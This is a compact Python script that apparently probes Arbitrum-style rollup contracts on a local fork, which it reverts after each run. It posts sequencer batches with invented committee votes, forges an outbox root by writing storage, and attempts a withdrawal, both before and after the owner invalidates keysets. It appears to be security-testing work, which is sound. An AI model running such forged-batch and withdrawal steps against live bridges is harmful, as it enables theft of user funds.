import os; os.environ['FP']='8613'
from pqr import *
D=json.load(open('ks.json')); RT='0x'+'c7'*20
AD='addSequencerL2BatchFromOrigin(uint256,bytes,uint256,address,uint256,uint256)'
import sys
for n,d in D.items():
    if len(sys.argv)>1 and n not in sys.argv[1:]: continue
    S=f.rpc('evm_snapshot',[]); I_=d['inbox']; BP=d['frm']; K=bytes.fromhex(d['ks'][2:]); br=d['bridge']; OB=d['outbox']; g=lambda a,s,ar=():int(f.sc(a,s,ar),16)
    try:
        ks_all=[K]+[bytes.fromhex(x) for x in json.load(open('ks_all.json')).get(n,[]) if bytes.fromhex(x)!=K] if os.path.exists('ks_all.json') else [K]
        def post(b):
            c_=g(I_,'batchCount()'); r=f.tx(BP,I_,cd(AD,(c_,b,g(I_,'totalDelayedMessagesRead()'),'0x'+'0'*40,g(br,'sequencerReportedSubMessageCount()'),g(br,'sequencerReportedSubMessageCount()')+1)),gas=3000000); return why(r)[:140],g(I_,'batchCount()')-c_
        vote=lambda k:b'\x88'+k+keccak(b'invented data')+(2**40).to_bytes(8,'big')+b'\1'+b'\x99'*96
        print('==',n,'poster',BP,'owner',d['owner'],'keysets',[k.hex()[:8] for k in ks_all],'valid',[g(I_,'isValidKeysetHash(bytes32)',(k,)) for k in ks_all])
        print('BEFORE invented committee vote',post(vote(K)),'| calldata',post(b'\0'+b'\1'*60),'| vote, unknown keyset',post(vote(b'\7'*32))[0][:60],'| other sender',end=' '); BP,o=ANY,BP; print(post(vote(K))[0][:70]); BP=o
        nt=f.sc(br,'nativeToken()'); nt=('0x'+nt[-40:]) if isinstance(nt,str) and len(nt)==66 and int(nt,16) else None; val=10**15
        it=keccak(encode_packed(['address','address','uint256','uint256','uint256','uint256','bytes'],[ME,RT,1,1,1,val,b''])); root=keccak(it); IX=2**31+12345
        for q in range(32): root=keccak(bytes(32)+root) if IX>>q&1 else keccak(root+bytes(32))
        pass
        for sl in range(0,12):
            z='0x'+keccak(root+w(sl)).hex(); o=f.rpc('eth_getStorageAt',[OB,z,'latest']); f.store(OB,z,5)
            if g(OB,'roots(bytes32)',(root,))==5: break
            f.store(OB,z,int(o,16))
        wd=lambda idx:why(f.tx(ANY,OB,cd('executeTransaction(bytes32[],uint256,address,address,uint256,uint256,uint256,uint256,bytes)',([bytes(32)]*32,IX,ME,RT,1,1,1,val,b'')),gas=2000000))[:140]
        bal=lambda:B(nt,RT) if nt else int(f.rpc('eth_getBalance',[RT,'latest']),16)
        s1=f.rpc('evm_snapshot',[]); print('withdrawal before',wd(0),bal(),'native token',nt); f.rpc('evm_revert',[s1])
        INV=lambda k:cd('invalidateKeysetHash(bytes32)',(k,)); print('stranger',why(f.tx(ANY,I_,INV(K)))[:90]); print('SETTING owner invalidates',[why(f.tx(d['owner'],I_,INV(k)))[:80] for k in ks_all])
        print('AFTER vote',[post(vote(k)) for k in ks_all],'| calldata',post(b'\0'+b'\1'*60),'| withdrawal',wd(0),bal())
    finally: print('back',f.rpc('evm_revert',[S]))
